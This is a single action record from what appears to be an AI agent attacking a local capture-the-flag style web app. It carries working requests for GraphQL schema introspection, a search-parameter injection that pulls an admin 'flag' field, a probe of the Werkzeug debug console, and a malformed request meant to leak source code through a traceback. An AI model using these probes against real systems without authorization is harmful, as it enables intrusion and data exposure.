# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"gs_introspection","params":{"body":"{\"query\":\"{ __schema { queryType { fields { name args { name type { name kind ofType { name } } } } } types { name kind fields { name } } } }\"}","content-type":"application/json","max-body-size":8000,"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"枚举 GraphQL schema 的 Query 字段、参数与全部类型","tool_name":"do_http_request"},{"identifier":"gs_admin_fields","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": \\\\\\\"admin\\\\\\\"}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"通过 search 注入查询 admin 记录并请求 flag 字段，验证 admin 专属字段回显","tool_name":"do_http_request"},{"identifier":"gs_console_page","params":{"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/console"},"reason":"获取 Werkzeug 调试器控制台页，确认 SECRET 与 EVALEX 配置暴露","tool_name":"do_http_request"},{"identifier":"gs_traceback_leak","params":{"body":"[]","content-type":"application/json","max-body-size":12000,"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 JSON 数组触发视图层未捕获异常，确认 500 traceback 是否回显 /app/app.py 源码","tool_name":"do_http_request"}]}
```

